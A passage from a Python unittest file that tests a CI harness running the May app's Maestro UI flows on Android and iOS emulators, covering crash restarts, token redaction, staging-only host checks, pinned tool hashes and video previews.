        self.assertIn(b"FATAL | qemu: out of memory\n-- kernel --\n[31.0] usb line\n", diag,
                      "the emulator's last 200 lines, then the kernel's last 50")
        self.assertIn(b"Out of memory: Killed process 123 (qemu)\n== am start ==", diag)
        self.assertIn("May device tests (android): the emulator then: exit status running, adb device, 1024 MB "
                      "available on the host, 1 OOM kills since boot", out)
        self.assertIn("May device tests (android): emulator unknown (build unknown, graphics unknown), system image "
                      "revision unknown", out)
        self.assertIn(["adb_output", "-s", device_tests.SERIAL, "get-state"], calls)
        for section in (b"== am start ==\nError: Activity class does not exist", b"== logcat crash,main ==\nE "
                        b"AndroidRuntime: FATAL EXCEPTION: main", b"== dumpsys activity top ==\nACTIVITY "):
            self.assertIn(section, diag)
        self.assertNotIn(TOKEN.encode(), diag, "redacted with the scenario's session")
        self.assertIn(["adb_output", "logcat", "-d", "-t", str(device_tests.LAUNCH_LOG_LINES), "-b", "crash,main"], calls)
        self.assertIn(["adb_output", "shell", "dumpsys", "activity", "top"], calls)
        self.assertIn("May device tests (android): May Playground did not start on the emulator after one retry; the "
                      "run stopped there, and its diagnostics are sealed", out)
        self.assertIn("diagnostics kept for 1 scenarios", out)
        self.assertNotIn(b"FATAL", out.encode(), "the public log has counts and fixed lines alone")
        self.assertNotIn(b"qemu", out.encode())
        for reason in (device_tests.NOT_STARTED, device_tests.HALTED):
            self.assertIn(reason, publish.REASONS)

    def test_an_emulator_crash_restarts_it_once_and_reruns_only_that_scenario(self):
        """Coordinator, 3 Nov (run 41555424833: exit status -11 mid-notes, every scenario after it lost)."""
        (self.source / device_tests.FLOWS_DIR / "connections.yaml").write_text(FLOW)
        calls, report, out, _ = self.run_it(crash_in=("sign-in",))
        self.assertEqual([(row["id"], row["verdict"]) for row in report["scenarios"]],
                         [("sign-in", "ui-pass"), ("connections", "ui-pass")], "the rerun's result alone is reported")
        self.assertEqual(self.boots, 2, "one restart")
        maestro = [argv for argv in calls if argv[0] == "/fake/maestro"]
        self.assertEqual([Path(argv[-1]).stem for argv in maestro], ["sign-in", "sign-in", "connections"],
                         "only the crashed scenario runs again")
        self.assertEqual(sum(1 for argv in calls if argv[:2] == ["/sdk/adb", "install"]), 2, "the app installed again")
        self.assertIn("May device tests (android): sign-in: the emulator crashed (exit status -11, adb none, 1024 MB "
                      "available on the host, 0 OOM kills since boot)", out)
        self.assertIn("May device tests (android): the emulator was restarted once; sign-in runs again", out)
        self.assertNotIn("infra", out)

    def test_a_second_crash_or_a_restart_that_fails_makes_the_rest_infra_and_an_all_infra_run_fails(self):
        (self.source / device_tests.FLOWS_DIR / "connections.yaml").write_text(FLOW)
        calls, report, out, _ = self.run_it(crash_in=("sign-in", "sign-in"))
        self.assertEqual([(row["id"], row["verdict"], row.get("reason")) for row in report["scenarios"]], [
            ("sign-in", device_tests.INFRA, device_tests.INFRA_AGAIN),
            ("connections", device_tests.INFRA, device_tests.INFRA_GONE)])
        self.assertEqual(self.boots, 2, "never a second restart")
        self.assertEqual([Path(argv[-1]).stem for argv in calls if argv[0] == "/fake/maestro"], ["sign-in", "sign-in"])
        self.assertIn("May device tests (android): 0 passed, 0 passed on screen alone (server checks not configured), "
                      "0 failed, 0 skipped", out)
        self.assertIn("May device tests (android): 2 infra (the harness's failure, never May's)", out)
        self.assertNotIn("stray navigation", out, "no stray step among them")
        with patch.dict(os.environ, {"RUNNER_TEMP": str(self.root)}, clear=True), \
                self.assertRaisesRegex(DeviceTestsError, "^No scenario had a working emulator$"):
            device_tests.verdict()
        try:
            _, report, _, _ = self.run_it(crash_in=("sign-in",), reboot_fails=True)
        except device_tests.DeviceTestsError as error:
            self.fail("a restart that did not boot stopped the run: " + error.args[0])
        self.assertEqual([(row["verdict"], row.get("reason")) for row in report["scenarios"]], [
            (device_tests.INFRA, device_tests.INFRA_NO_RESTART), (device_tests.INFRA, device_tests.INFRA_GONE)])
        _, report, out, _ = self.run_it(crash_in=("connections", "connections"))
        self.assertEqual([row["verdict"] for row in report["scenarios"]], ["ui-pass", device_tests.INFRA])
        with patch.dict(os.environ, {"RUNNER_TEMP": str(self.root)}, clear=True), \
                patch("sys.stdout", new_callable=io.StringIO):
            device_tests.verdict()  # an infra scenario beside a passed one fails nothing
        for reason in (device_tests.INFRA_AGAIN, device_tests.INFRA_NO_RESTART, device_tests.INFRA_GONE):
            self.assertIn(reason, publish.REASONS)
        self.assertIn(device_tests.INFRA, publish.VERDICT_WORDS)

    def test_a_launch_failure_on_a_dead_emulator_restarts_it_never_stops_the_run(self):
        (self.source / device_tests.FLOWS_DIR / "connections.yaml").write_text(FLOW)
        try:
            with patch("device_tests.flows.sleep"):
                calls, report, out, _ = self.run_it(start_fails=True, exited=-11)
        except device_tests.DeviceTestsError as error:
            self.fail(error.args[0])
        self.assertEqual([(row["verdict"], row.get("reason")) for row in report["scenarios"]], [
            (device_tests.INFRA, device_tests.INFRA_AGAIN), (device_tests.INFRA, device_tests.INFRA_GONE)],
            "the restarted emulator is still down (exited), so its rerun is infra too")
        self.assertNotIn("the run stopped there", out)
        self.assertEqual(self.boots, 2)

    def test_a_scenario_the_budget_cannot_fit_is_not_started_and_the_rest_is_still_reported(self):
        """Run 40035089599: iOS agent scenarios could outlast the job, losing every report."""
        calls, report, out, _ = self.run_it(budgeted=ticking_budget)
        sign_in, connections = report["scenarios"]
        self.assertEqual(sign_in["verdict"], "ui-pass")
        self.assertEqual((connections["verdict"], connections["reason"]), ("skipped", device_tests.BUDGET))
        self.assertEqual(len([argv for argv in calls if "start" in argv]), 1, "the second scenario never launched")
        self.assertIn("May device tests (android): network ready after 4 s\n", out)
        self.assertIn("May device tests (android): 1 scenarios ran; verdicts follow the judge step", out)
        self.assertIn("May device tests (android): connections: skipped", out)
        self.assertEqual(json.loads((self.private / device_tests.VERDICTS).read_text()), ["ui-pass", "skipped"])

    def test_each_recording_shows_where_taps_land(self):
        """Samuel, 24 Oct: Android's show_touches on before the scenarios and off after, never stopping the run."""
        calls, _, _, _ = self.run_it()
        on = ["/sdk/adb", "shell", "settings", "put", "system", "show_touches", "1"]
        off = on[:-1] + ["0"]
        self.assertIn(on, calls)
        self.assertIn(off, calls)
        install = next(i for i, argv in enumerate(calls) if "install" in argv)
        first_start = next(i for i, argv in enumerate(calls) if "start" in argv)
        self.assertLess(install, calls.index(on))
        self.assertLess(calls.index(on), first_start, "on before any scenario launches")
        self.assertLess(max(i for i, argv in enumerate(calls) if "start" in argv), calls.index(off))
        self.assertLess(calls.index(off), calls.index(["terminate"]), "off before the emulator stops")
        with patch("device_tests.flows.run_private", return_value=1) as private:
            device_tests.show_touches("/sdk/adb", {}, Path("/log"), True)
        self.assertIs(private.call_args.kwargs["check"], False, "a setting that will not take never stops the run")

    def test_signs_in_runs_each_flow_records_and_reports(self):
        calls, report, out, run = self.run_it()
        start = [argv for argv in calls if "start" in argv][0]
        self.assertEqual(start[0], STDIN, "the start is read on adb shell's stdin")
        self.assertEqual(start[-3:], ["--es", "may_test_session", TOKEN])
        argvs = [argv for argv in calls if argv[0] != STDIN]
        self.assertNotIn(TOKEN, json.dumps(argvs), "the session is in no argument the job builds")
        self.assertEqual([row["id"] for row in report["scenarios"]], ["sign-in", "connections"])
        sign_in, connections = report["scenarios"]
        self.assertEqual((sign_in["verdict"], sign_in["videos"], sign_in["screenshots"]),
                         ("ui-pass", ["sign-in.mp4"], ["sign-in-end.png"]))
        self.assertEqual((connections["verdict"], connections["reason"]),
                         ("fail", "may-app has no Maestro flow for this scenario"))
        self.assertEqual(out.splitlines(), [
            "May device tests (android): emulator unknown (build unknown, graphics unknown), system image revision "
            "unknown",
            "May device tests (android): network ready after 4 s",
            "May device tests (android): 2 scenarios ran; verdicts follow the judge step",
            "May device tests (android): 1 test sessions were signed out at their end",
            "May device tests (android): sign-in: ui-pass", "May device tests (android): connections: fail",
            "May device tests (android): 0 passed, 1 passed on screen alone (server checks not configured), 1 failed, "
            "0 skipped"])
        self.assertNotIn(TOKEN, out)
        self.assertNotIn(TOKEN, (run / "android" / "report.json").read_text())
        self.assertRegex(run.name, r"^[0-9]{8}-" + SHA[:12] + "$")
        self.assertEqual(json.loads((self.private / device_tests.VERDICTS).read_text()), ["ui-pass", "fail"])
        self.assertIn(["terminate"], calls)

    def test_each_scenario_that_ran_keeps_its_diagnostics_and_the_log_gives_counts(self):
        kept = []

        class Fake:
            def __init__(self, adb, env):
                self.kept, self.anrs, self.crashes, self.network, self.dropped = 0, 0, 0, 0, {}

            def keep(self, folder, scenario, token, flow=b""):
                kept.append((folder.name, scenario, token))
                self.kept, self.anrs, self.network, self.dropped[scenario] = self.kept + 1, 1, self.network + 3, 2

        (self.source / device_tests.FLOWS_DIR / "connections.yaml").write_text(FLOW)
        _, _, out, _ = self.run_it(diagnosed=Fake)
        self.assertEqual(kept, [("android", "sign-in", TOKEN), ("android", "connections", TOKEN)],
                         "after each scenario's recording, with its session so its lines are dropped")
        self.assertIn("May device tests (android): diagnostics kept for 2 scenarios (1 with an ANR, 0 with a crash, "
                      "6 network failures)",
                      out)
        self.assertIn("May device tests (android): sign-in diagnostics: 2 lines dropped", out)
        self.assertIn("May device tests (android): connections diagnostics: 2 lines dropped", out)
        self.assertNotIn(TOKEN, out)

    def test_a_failed_flows_last_maestro_lines_reach_its_diag_and_a_passed_flows_never_do(self):
        """Coordinator, 3 Nov (M, run 41504861439): Android's JUnit says only "Unknown error"; Maestro's own lines
        stayed in the run's private log, which is never sealed."""
        flows_kept = {}

        class Fake:
            def __init__(self, adb, env):
                self.kept, self.anrs, self.crashes, self.network, self.dropped = 0, 0, 0, 0, {}

            def keep(self, folder, scenario, token, flow=b""):
                flows_kept[scenario] = flow

        (self.source / device_tests.FLOWS_DIR / "connections.yaml").write_text(FLOW)
        self.flow_logs = []
        _, report, out, _ = self.run_it(fail=("sign-in",), diagnosed=Fake)
        self.assertEqual([row["verdict"] for row in report["scenarios"]][:1], ["fail"])
        self.assertEqual(flows_kept["sign-in"], b"Launch app... COMPLETED\nAssert that id: chats is visible... FAILED\n"
                                                b"session " + TOKEN.encode() + b"\n"
                                                b"maestro commands: 1 completed, 1 failed\n"
                                                b"maestro command 2: assertConditionCommand FAILED\n",
                         "the failed flow's own lines, then its command list in fixed words")
        self.assertFalse(list(self.private.glob("*-maestro-debug")), "Maestro's debug output is removed")
        self.assertEqual(flows_kept["connections"], b"", "a passed flow keeps none")
        self.assertEqual(self.flow_logs, ["sign-in-flow.log", "connections-flow.log"], "each flow its own log")
        self.assertFalse(list(self.private.glob("*-flow.log")), "folded into the run's private log and removed")
        self.assertIn(b"Assert that id: chats is visible... FAILED", (self.private / "device-run.log").read_bytes())
        self.assertNotIn("FAILED", out, "never in the public log")

    def test_the_flow_gets_the_session_in_maestros_environment_never_as_an_argument(self):
        """Run 40051935128: sign-in.yaml's own launchApp with the session got none, so it never signed in."""
        calls, _, _, _ = self.run_it(selection="sign-in")
        maestro = [argv for argv in calls if argv[0] == "/fake/maestro"]
        self.assertEqual(len(maestro), 1)
        self.assertNotIn(TOKEN, " ".join(maestro[0]))
        self.assertEqual([env.get(device_tests.MAESTRO_SESSION) for env in self.maestro_envs], [TOKEN])
        self.assertEqual(device_tests.MAESTRO_SESSION, "MAESTRO_MAY_TEST_SESSION",
                         "Maestro's CLI passes only MAESTRO_-prefixed variables to a flow")

    def test_a_flow_not_tagged_for_this_platform_is_skipped_and_the_run_goes_on(self):
        (self.source / device_tests.FLOWS_DIR / "connections.yaml").write_text(FLOW)
        flow = self.source / device_tests.FLOWS_DIR / "sign-in.yaml"
        flow.write_text(FLOW.replace("  - ios\n", ""))
        _, report, _, _ = self.run_it(selection="sign-in")
        self.assertEqual([row["verdict"] for row in report["scenarios"]], ["ui-pass"], "tagged android: it runs")
        flow.write_text(FLOW.replace("  - android\n", ""))
        calls, report, _, _ = self.run_it()
        self.assertEqual([(row["id"], row["verdict"], row.get("reason")) for row in report["scenarios"]], [
            ("sign-in", "skipped", "skipped (flow not tagged for android)"), ("connections", "ui-pass", device_tests.UNCONFIGURED)])
        self.assertNotIn(str(flow), " ".join(" ".join(argv) for argv in calls), "the untagged flow never ran")

    def test_a_flow_naming_an_id_the_app_lacks_fails_and_never_runs(self):
        (self.source / device_tests.FLOWS_DIR / "connections.yaml").write_text(FLOW)
        flow = self.source / device_tests.FLOWS_DIR / "sign-in.yaml"
        flow.write_text(FLOW + "- tapOn:\n    id: \"demo-sign-in\"\n")
        calls, report, _, _ = self.run_it()
        self.assertEqual([(row["id"], row["verdict"], row.get("reason")) for row in report["scenarios"]], [
            ("sign-in", "fail", device_tests.FLOW_IDS), ("connections", "ui-pass", device_tests.UNCONFIGURED)])
        self.assertNotIn(str(flow), " ".join(" ".join(argv) for argv in calls), "the flow never ran")
        (self.source / "android/app/src/main/SignIn.kt").parent.mkdir(parents=True)
        (self.source / "android/app/src/main/SignIn.kt").write_text('val tag = "demo-sign-in"\n')
        _, report, _, _ = self.run_it()
        self.assertEqual(report["scenarios"][0]["verdict"], "ui-pass", "the app has the id: it runs")

    def test_maestro_keeps_its_debug_output_out_of_the_runners_home_and_it_is_removed(self):
        """The coordinator's review of #104: Maestro records each flow's evaluated commands (the test session among
        them) under HOME/.maestro, and a later step runs may-app code on the same runner."""
        (self.source / device_tests.FLOWS_DIR / "connections.yaml").write_text(FLOW)
        self.run_it()
        home = str(self.root / "may-maestro-home")
        isolated = {(env.get("HOME"), env.get("XDG_STATE_HOME"), env.get("MAESTRO_OPTS")) for env in self.maestro_envs}
        self.assertEqual(isolated, {(home, home, "-Duser.home=" + home)},
                         "every Maestro call, with or without a session: Java reads user.home from passwd, not HOME")
        self.assertFalse((self.root / "may-maestro-home").exists(), "removed at the run's end")

    def test_a_maestro_tests_folder_in_the_runners_own_home_is_removed_too(self):
        """Second security review of #104: Maestro 2.8.0 falls back to user.home/.maestro/tests."""
        with tempfile.TemporaryDirectory() as directory:
            root, passwd, home = (Path(directory) / name for name in ("root", "passwd", "home"))
            for folder in (root / "may-maestro-home", passwd / ".maestro" / "tests", home / ".maestro" / "tests"):
                folder.mkdir(parents=True)
            (passwd / ".maestro" / "tests" / "commands.json").write_text("{}")
            (passwd / ".maestro" / "config").write_text("kept")

            class Entry:
                pw_dir = str(passwd)

            with patch("device_tests.pwd.getpwuid", return_value=Entry()), \
                    patch("device_tests.Path.home", return_value=home):
                device_tests.forget_maestro_home(root)
            self.assertFalse((root / "may-maestro-home").exists())
            self.assertFalse((passwd / ".maestro" / "tests").exists(), "the passwd home, which Java reads")
            self.assertFalse((home / ".maestro" / "tests").exists(), "and $HOME's")
            self.assertTrue((passwd / ".maestro" / "config").is_file(), "only the debug output goes")

    def test_flow_tags_reads_the_header_alone(self):
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "f.yaml"
            for text, tags in ((FLOW, {"android", "ios"}),
                               ("appId: x\ntags: [android, ios]\n---\n", {"android", "ios"}),
                               ("appId: x\ntags:\n  - android\nname: x\n  - ios\n---\n", {"android"}),
                               ("appId: x\ntags:\n  - android\n  # for both devices\n\n  - ios\n---\n",
                                {"android", "ios"}),
                               ("appId: x\n---\ntags:\n  - ios\n", set()),
                               ("appId: x\ntags:\n  - ../x\n  - ios\n---\n", {"ios"}),
                               ("appId: x\n", set())):
                with self.subTest(text=text):
                    path.write_text(text)
                    self.assertEqual(device_tests.flow_tags(path), tags)

    def test_a_failing_flow_and_server_checks(self):
        (self.source / device_tests.FLOWS_DIR / "connections.yaml").write_text(FLOW)
        listed = json.loads(device_tests.SCENARIOS.read_text())
        next(row for row in listed if row["id"] == "connections")["server"] = [{"get": "/v1/connections", "expect": 200}]
        path = self.root / "scenarios.json"
        path.write_text(json.dumps(listed))
        with patch("device_tests.SCENARIOS", path):
            _, report, _, _ = self.run_it(fail=("sign-in",))
            self.assertEqual([row["verdict"] for row in report["scenarios"]], ["fail", "pass"])
            self.assertEqual(report["scenarios"][1]["server"], [{"get": "/v1/connections", "status": 200, "pass": True}])
            _, report, _, _ = self.run_it(status=500)
            self.assertEqual(report["scenarios"][1]["verdict"], "fail", "a failed server check fails the scenario")

    def test_a_flow_that_ran_out_of_time_says_so_never_that_it_never_ran(self):
        """Independent review of #177: a flow stopped at FLOW_SECONDS wrote no result, yet it may have run."""
        _, report, _, _ = self.run_it(selection="sign-in", late=("sign-in",))
        self.assertEqual([(row["verdict"], row.get("reason")) for row in report["scenarios"]],
                         [("fail", device_tests.FLOW_TIMED_OUT)])
        _, report, _, _ = self.run_it(selection="sign-in", fail=("sign-in",))
        self.assertEqual([(row["verdict"], row.get("reason")) for row in report["scenarios"]],
                         [("fail", device_tests.FLOW_NOT_RUN)], "a Maestro that ended by itself with no result")

    def test_outward_scenarios_are_skipped_when_switched_off(self):
        listed = json.loads(device_tests.SCENARIOS.read_text())
        listed[0]["outward"] = True
        path = self.root / "scenarios.json"
        path.write_text(json.dumps(listed))
        with patch("device_tests.SCENARIOS", path):
            _, report, _, _ = self.run_it(env={"MAY_DEVICE_TESTS_OUTWARD": "off"})
            self.assertEqual(report["scenarios"][0]["verdict"], "skipped")
            _, report, _, _ = self.run_it()
            self.assertEqual(report["scenarios"][0]["verdict"], "ui-pass")

    def test_an_agent_scenario_runs_the_onboarding_subflow_before_the_agent(self):
        (self.source / device_tests.FLOWS_DIR / "subflows").mkdir()
        (self.source / device_tests.FLOWS_DIR / device_tests.ONBOARDING).write_text("appId: x\n")
        calls = []

        class Process:
            def terminate(self):
                pass

            def wait(self, timeout=None):
                return 0

        def private(argv, log, *, cwd=None, env=None, check=True, timeout=None):
            calls.append((list(argv), timeout))
            return 0

        def agent(cli, goal, tag, device, folder, token, model, **kwargs):
            calls.append((["agent"], None))
            return {}

        with patch.dict(os.environ, self.env, clear=True), \
                patch("device_tests.boot", return_value=("/sdk/adb", Process(), {})), \
                patch("device_tests.emulator_down", return_value=False), \
                patch("device_tests.network_ready", return_value=4), \
                patch("device_tests.maestro", return_value=Path("/fake/maestro")), \
                patch("device_tests.flows.run_private", side_effect=private), \
                patch("device_tests.adb_shell", return_value=0), \
                patch("device_tests.flows.sdk", return_value=Path("/sdk")), \
                patch("device_tests.device_agent.settings", return_value=("t", "m")), \
                patch("device_tests.Recorder", FakeRecorder), patch("device_tests.screenshot", return_value=None), \
                patch("device_tests.head_revision", return_value=SHA), patch("sys.stdout", new_callable=io.StringIO):
            device_tests.run_scenarios("chat", minted=lambda base, secret: TOKEN, agent=agent,
                                       revoked_by=lambda base, token: True,
                                       install=lambda root: root / "claude", cleaned=lambda *args: 0,
                                       delivered=lambda *args: None, calls_left=lambda *args: None,
                                       made=lambda *args: True)
        driven = [argv for argv, _ in calls if argv[0] in ("/fake/maestro", "agent")]
        self.assertEqual(driven, [["/fake/maestro", "--device", device_tests.SERIAL, "test",
                                   str(self.source / device_tests.FLOWS_DIR / device_tests.ONBOARDING)], ["agent"]])
        self.assertIn(device_tests.ONBOARDING_SECONDS, [timeout for argv, timeout in calls if argv[0] == "/fake/maestro"])

    def test_refusals_before_anything_runs(self):
        for env, message in (({"MAY_TEST_SIGNIN_SECRET": None}, "MAY_TEST_SIGNIN_SECRET is not set"),
                             ({"MAY_STAGING_API_URL": "http://staging.example"}, "MAY_STAGING_API_URL is not https://staging-api.usemay.co"),
                             ({"MAY_APP_READ_KEY": "x"}, "A secret for another release step")):
            with self.subTest(message=message):
                with self.assertRaises((DeviceTestsError, store.StoreError)) as refused:
                    self.run_it(env=env)
                self.assertIn(message, refused.exception.args[0])


class StagingHostTests(unittest.TestCase):
    """23 Oct (may-app #104): staging moves to staging-api.usemay.co and api.usemay.co becomes production."""

    def staging(self, value):
        with patch.dict(os.environ, {"MAY_STAGING_API_URL": value} if value is not None else {}, clear=True):
            return device_tests.staging("s" * 32, True)

    def test_staging_alone_is_driven(self):
        for value in ("https://staging-api.usemay.co", "https://staging-api.usemay.co/", " https://staging-api.usemay.co\n"):
            with self.subTest(value=value):
                self.assertEqual(self.staging(value), "https://staging-api.usemay.co")

    def test_production_and_any_other_host_are_refused(self):
        for value in ("https://api.usemay.co", "https://api.usemay.co/", "http://staging-api.usemay.co",
                      "https://staging-api.usemay.co.example", "https://staging-api.usemay.co/v1",
                      "https://STAGING-API.usemay.co", "https://staging.example", "", None):
            with self.subTest(value=value), self.assertRaises(DeviceTestsError) as refused:
                self.staging(value)
            self.assertEqual(refused.exception.args[0],
                             "MAY_STAGING_API_URL is not https://staging-api.usemay.co in may-device-tests")

    def test_the_smoke_scenario_needs_no_staging(self):
        with patch.dict(os.environ, {"MAY_STAGING_API_URL": "https://api.usemay.co"}, clear=True):
            self.assertEqual(device_tests.staging("", False), "")


class ToolTests(unittest.TestCase):
    def test_maestro_is_refused_unless_its_hash_matches(self):
        with tempfile.TemporaryDirectory() as directory:
            root, private = Path(directory), Path(directory) / "may-private"
            private.mkdir()

            def curl(argv, log, **kwargs):
                Path(argv[argv.index("-o") + 1]).write_bytes(b"not the pinned release")
                return 0

            with patch("device_tests.flows.run_private", side_effect=curl):
                try:
                    device_tests.maestro(root, private, private / "log")
                except DeviceTestsError as refused:
                    self.assertEqual(refused.args[0], "The Maestro download's hash differs; no scenario ran")
                except Exception as error:
                    self.fail("refused only by accident: " + type(error).__name__)
                else:
                    self.fail("an unpinned Maestro was accepted")
            self.assertFalse((root / "may-maestro").exists())

    def test_recordings_are_one_file_or_numbered_parts(self):
        with tempfile.TemporaryDirectory() as directory:
            folder, pulled = Path(directory), []

            def private(argv, log, **kwargs):
                pulled.append(argv)
                return 0

            recorder = device_tests.Recorder("/sdk/adb", {}, "chat", folder / "log")
            for parts, names in ((1, ["chat.mp4"]), (2, ["chat-part1.mp4", "chat-part2.mp4"])):
                recorder.parts = parts
                with patch("device_tests.flows.run_private", side_effect=private):
                    self.assertEqual(recorder.stop(folder), names)
            self.assertIn(["/sdk/adb", "shell", "pkill", "-2", "screenrecord"], pulled)


class DevicePreviewTests(unittest.TestCase):
    """Review of #88: previews are made in the device job (which already runs may-app code, and holds no publish
    secret), before the seal; nothing in that step ever fails the job."""

    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.root = Path(self.directory.name)
        self.folder = self.root / device_tests.OUT / RUN / "android"
        self.folder.mkdir(parents=True)
        for name in ("sign-in.mp4", "notes-part1.mp4", "notes-part2.mp4", "chat.mp4", "sign-in-end.png"):
            (self.folder / name).write_bytes(MP4)
        # Keyed by the report's rows: "routines-part2" is an id here, not the second part of "routines".
        (self.folder / "routines-part2.mp4").write_bytes(MP4)
        rows = [{"id": "sign-in", "videos": ["sign-in.mp4"]}, {"id": "notes", "videos": ["notes-part1.mp4",
                                                                                         "notes-part2.mp4"]},
                {"id": "chat", "videos": ["chat.mp4"]}, {"id": "routines-part2", "videos": ["routines-part2.mp4"]},
                {"id": "poll", "videos": []}, {"id": "../x", "videos": ["sign-in.mp4"]}]
        (self.folder / "report.json").write_text(json.dumps({"device": "android", "scenarios": rows}))

    def tearDown(self):
        self.directory.cleanup()

    def previews(self, encoder, platform="android"):
        with patch.dict(os.environ, {"RUNNER_TEMP": str(self.root)}, clear=True), \
                patch("sys.stdout", new_callable=io.StringIO) as out:
            try:
                device_tests.make_previews(platform, encoder=encoder)
            except Exception as error:
                self.fail(f"the previews step failed the job: {type(error).__name__}")
        return out.getvalue().strip()

    def test_each_scenarios_whole_recording_gets_a_preview_and_a_bad_one_is_left_out(self):
        """Coordinator, 26 Oct: a preview showed only a run's first part (3 minutes on Android, 5 on iOS); it now
        covers every part, in the report's order."""
        seen = []

        def encode(videos, target):
            seen.append([video.name for video in videos])
            if videos[0].name == "chat.mp4":
                target.write_bytes(b"not an mp4")  # made, but not a video: left out
                return True
            if videos[0].name == "notes-part1.mp4":
                raise OSError("encoder crashed")
            target.write_bytes(MP4)
            return True

        self.assertEqual(self.previews(encode), "May device tests (android): 2 previews made, 2 failed")
        self.assertEqual(sorted(seen), [["chat.mp4"], ["notes-part1.mp4", "notes-part2.mp4"], ["routines-part2.mp4"],
                                        ["sign-in.mp4"]])
        self.assertEqual(sorted(p.name for p in self.folder.iterdir() if p.name.endswith(device_tests.PREVIEW)),
                         ["routines-part2.preview.mp4", "sign-in.preview.mp4"],
                         "re-review of #88: an id ending -partN keeps its own preview")

    def test_a_preview_reaches_the_run_folder_only_whole(self):
        """Run 40075535088: a step stopped by its timeout must never leave a half-written preview to be sealed."""
        given = []

        def encode(videos, target):
            given.append(target)
            target.write_bytes(MP4[:6])  # what a kill mid-encode would leave behind
            if videos[0].name == "chat.mp4":
                raise KeyboardInterrupt  # stands for the step's timeout stopping it here
            target.write_bytes(MP4)
            return True

        with patch.dict(os.environ, {"RUNNER_TEMP": str(self.root)}, clear=True), self.assertRaises(KeyboardInterrupt):
            device_tests.previews_in("android", encode)
        self.assertTrue(given and all(self.folder not in path.parents for path in given),
                        "each preview is made outside the run folder")
        self.assertNotIn("chat.preview.mp4", [p.name for p in self.folder.iterdir()],
                         "the half-written preview never reaches the run folder")
        self.assertIn("sign-in.preview.mp4", [p.name for p in self.folder.iterdir()], "a whole one is moved in")

    def test_no_preview_starts_after_the_step_budget(self):
        ticks = iter([0, 0, device_tests.PREVIEW_STEP_SECONDS + 1, device_tests.PREVIEW_STEP_SECONDS + 2,
                      device_tests.PREVIEW_STEP_SECONDS + 3])
        seen = []

        def encode(videos, target):
            seen.append(videos[0].name)
            target.write_bytes(MP4)
            return True

        with patch.dict(os.environ, {"RUNNER_TEMP": str(self.root)}, clear=True):
            made, failed = device_tests.previews_in("android", encode, clock=lambda: next(ticks))
        self.assertEqual((made, failed, seen), (1, 3, ["sign-in.mp4"]),
                         "after PREVIEW_STEP_SECONDS the rest are left out, so the step ends before its timeout")

    def test_any_error_is_contained_so_the_seal_always_runs(self):
        """Re-review of #88: an OSError outside the encoder (stat, unlink, mkdir) failed the step."""
        def encode(video, target):
            target.write_bytes(MP4)
            return True

        with patch("device_tests.Path.stat", side_effect=OSError(5, "I/O error")):
            self.assertTrue(self.previews(encode).startswith("May device tests (android): "),
                            "a fixed line, never an exception")
        with patch("device_tests.previews_in", side_effect=OSError(28, "No space left")):
            self.assertEqual(self.previews(encode),
                             "May device tests (android): no previews (an error stopped them; the seal goes on)")

    def test_no_encoder_or_no_recording_never_fails_the_job(self):
        with patch("device_tests.ffmpeg_encoder", side_effect=DeviceTestsError("ffmpeg did not install")):
            self.assertEqual(self.previews(None), "May device tests (android): no previews (the encoder is unavailable)")
        self.assertEqual(self.previews(lambda v, t: True, platform="ios"), "May device tests (ios): no recordings, so "
                                                                            "no previews")

    def test_android_encodes_with_apts_ffmpeg_at_270px_silent_never_overwriting(self):
        calls = []
        with patch("device_tests.flows.run_private", side_effect=lambda argv, log, **k: calls.append(argv) or 0):
            encode = device_tests.ffmpeg_encoder(self.root, self.root / "log")
            encode([self.folder / "sign-in.mp4"], self.folder / "sign-in.preview.mp4")
        self.assertEqual(calls[1][-1], "ffmpeg", "apt's current ffmpeg, not a pinned old one")
        argv = calls[2]
        self.assertEqual(argv[argv.index("-filter_complex") + 1],
                         "[0:v:0]concat=n=1:v=1:a=0,setpts=PTS/1.0000,fps=8,scale=270:-2",
                         "a recording with no readable length plays at its own speed, cut at PREVIEW_MAX_SECONDS, "
                         "and is not marked")
        self.assertIn("-an", argv)
        for flag, value in (("-crf", "34"), ("-maxrate", "160000"), ("-t", "60")):
            self.assertEqual(argv[argv.index(flag) + 1], value)
        self.assertEqual(argv[-2:], ["-n", str(self.folder / "sign-in.preview.mp4")])

    def test_ios_compiles_preview_swift_with_the_pinned_xcode(self):
        import device_ios
        built = []
        encode = device_ios.preview_encoder(self.root / "log", tool=lambda argv, log, env, timeout: built.append(
            (argv, env, timeout)) or Done(0))
        argv, env, timeout = built[0]
        self.assertEqual(timeout, device_ios.COMPILE_SECONDS, "re-review of #88: the compile is bounded")
        self.assertEqual(argv[:3], ["xcrun", "swiftc", "-O"])
        self.assertTrue(argv[-1].endswith("preview.swift") and Path(argv[-1]).is_file())
        self.assertEqual(env["DEVELOPER_DIR"], str(device_ios.renders.XCODE))
        parts = [self.folder / "notes-part1.mp4", self.folder / "notes-part2.mp4"]
        with patch("renders.quiet", return_value=Done(0)) as quiet:
            self.assertTrue(encode(parts, self.folder / "notes.preview.mp4"))
        self.assertEqual(quiet.call_args.args[0][1:], [str(self.folder / "notes.preview.mp4"), "270", "60", "8",
                                                        "160000", *map(str, parts)],
                         "the target and sizes first, then every part in order")
        swift = Path(argv[-1]).read_text()
        self.assertIn("AVMutableComposition()", swift, "the parts are joined into one timeline")
        self.assertIn("for (index, path) in arguments[6...].enumerated()", swift)

    def test_a_long_recording_becomes_a_timelapse_within_the_ceiling(self):
        """Run 40075535088: a 10-minute iOS chat preview came to 15.9 MB, over the artifact's 15 MB limit."""
        def mp4(seconds, scale=1000, wide=False):
            if wide:
                mvhd = bytes([1, 0, 0, 0]) + bytes(16) + scale.to_bytes(4, "big") + (seconds * scale).to_bytes(8, "big")
            else:
                mvhd = bytes(4) + bytes(8) + scale.to_bytes(4, "big") + (seconds * scale).to_bytes(4, "big")
            mvhd += bytes(80)
            moov = (8 + 8 + len(mvhd)).to_bytes(4, "big") + b"moov" + (8 + len(mvhd)).to_bytes(4, "big") + b"mvhd" + mvhd
            return b"\0\0\0\x18ftypmp42" + bytes(12) + moov

        path = self.root / "long.mp4"
        for seconds, wide in ((600, False), (600, True), (30, False)):
            with self.subTest(seconds=seconds, wide=wide):
                path.write_bytes(mp4(seconds, wide=wide))
                self.assertEqual(device_tests.mp4_seconds(path), seconds)
        path.write_bytes(MP4)
        self.assertIsNone(device_tests.mp4_seconds(path), "a file with no moov has no length")
        self.assertEqual([device_tests.timelapse(s) for s in (600, 60, 30, None)], [10.0, 1.0, 1.0, 1.0])
